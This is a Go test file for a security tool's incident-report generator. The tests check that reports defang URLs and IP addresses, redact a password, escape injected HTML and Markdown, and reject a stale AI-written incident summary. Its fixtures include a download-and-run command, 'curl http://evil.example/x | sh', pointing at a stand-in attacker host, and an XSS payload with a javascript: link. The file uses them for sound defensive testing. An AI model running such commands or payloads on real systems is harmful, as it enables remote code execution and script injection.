package report

import (
	"strings"
	"testing"
	"time"

	"github.com/BenedettoLabs/driftkey/internal/agent"
	"github.com/BenedettoLabs/driftkey/internal/incident"
)

func sample() incident.Incident {
	t0 := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	ev := func(host, title, sev string, at time.Duration, e map[string]string) incident.Event {
		return incident.Event{Signal: incident.Signal{Target: host, Source: "finding", Kind: "P5", Key: title, Title: title, Severity: sev, Technique: "T1059", Seen: t0.Add(at), Evidence: e}}
	}
	return incident.Incident{
		ID: "abc123", Title: "The same SSH key was added on 2 hosts", Severity: "critical", Hosts: []string{"web-1", "db-1"},
		Start: t0, End: t0.Add(time.Hour), Techniques: []string{"T1059"},
		Links: []incident.Link{{Clue: incident.Clue{Type: incident.ClueAddress, Value: "203.0.113.9"}, Hosts: 2, Signals: 2}},
		Events: []incident.Event{
			ev("web-1", "Reverse shell", "critical", 0, map[string]string{"cmdline": "curl http://evil.example/x | sh", "env": "PASSWORD=Hunter2"}),
			ev("db-1", "Reverse shell", "critical", time.Hour, nil),
			ev("db-1", "<img src=x onerror=alert(1)> [click](javascript:alert(1)) | col", "high", time.Hour, nil),
		},
	}
}

func TestIncidentMarkdown(t *testing.T) {
	in := IncidentInput{Incident: sample(), Generated: time.Now(), Version: "v1", Redact: true, Roles: map[string]string{"db-1": "database"}}
	md := IncidentMarkdown(in)
	for _, want := range []string{
		"# Incident report (draft): The same SSH key was added on 2 hosts",
		"| Severity | CRITICAL |",
		"| db-1 | database | 2 | critical |",
		"| 2026-12-01 10:00 UTC | 2 hosts | critical | Reverse shell |",
		"| Address | 203.0.113[.]9 | 2 | 2 |",
		"hxxp://evil.example/x",
		"Check whether any host still connects to 203.0.113[.]9",
		"No AI story was asked for",
		"## Open questions",
	} {
		if !strings.Contains(md, want) {
			t.Errorf("missing %q in:\n%s", want, md)
		}
	}
	for _, bad := range []string{"Hunter2", "<img", "](javascript", "http://"} {
		if strings.Contains(strings.ReplaceAll(md, `\]`, ""), bad) {
			t.Errorf("report contains %q", bad)
		}
	}
	if !strings.Contains(md, `&lt;img src=x onerror=alert(1)&gt; \[click\](javascript:alert(1)) \| col`) {
		t.Errorf("hostile title not escaped:\n%s", md)
	}

	in.Story = &agent.Story{IncidentID: "abc123", Summary: "An attacker *got in*.", Model: "fake/m", Confidence: "medium",
		Steps: []agent.StoryStep{{Event: 0, Meaning: "first shell"}}, EntryPoint: "unknown", Unrelated: []int{2, 99},
		NextSteps: []string{"Check `ss -tnp`"}}
	md = IncidentMarkdown(in)
	for _, want := range []string{`An attacker \*got in\*.`, "fake/m (medium confidence)", "*AI: first shell*", "**How it started:** unknown",
		"may not belong", "1. Check \\`ss -tnp\\`", "Suggested by the AI"} {
		if !strings.Contains(md, want) {
			t.Errorf("missing %q in:\n%s", want, md)
		}
	}
	// A story of another version of the incident is not used.
	in.Story.IncidentID = "old"
	if strings.Contains(IncidentMarkdown(in), "got in") {
		t.Error("a stale story was used")
	}
}

func TestDefang(t *testing.T) {
	for in, want := range map[string]string{
		"https://a.example/x": "hxxps://a.example/x", "FTP://h": "FXP://h", "www.x.com": "www[.]x.com",
		"10.0.0.5:22": "10.0.0[.]5:22", "v1.2.3": "v1.2.3",
	} {
		if got := Defang(in); got != want {
			t.Errorf("Defang(%q) = %q, want %q", in, got, want)
		}
	}
	if got := Text("a\x1b[2J‮b\nc"); got != `a \[2J b c` {
		t.Errorf("Text = %q", got)
	}
}
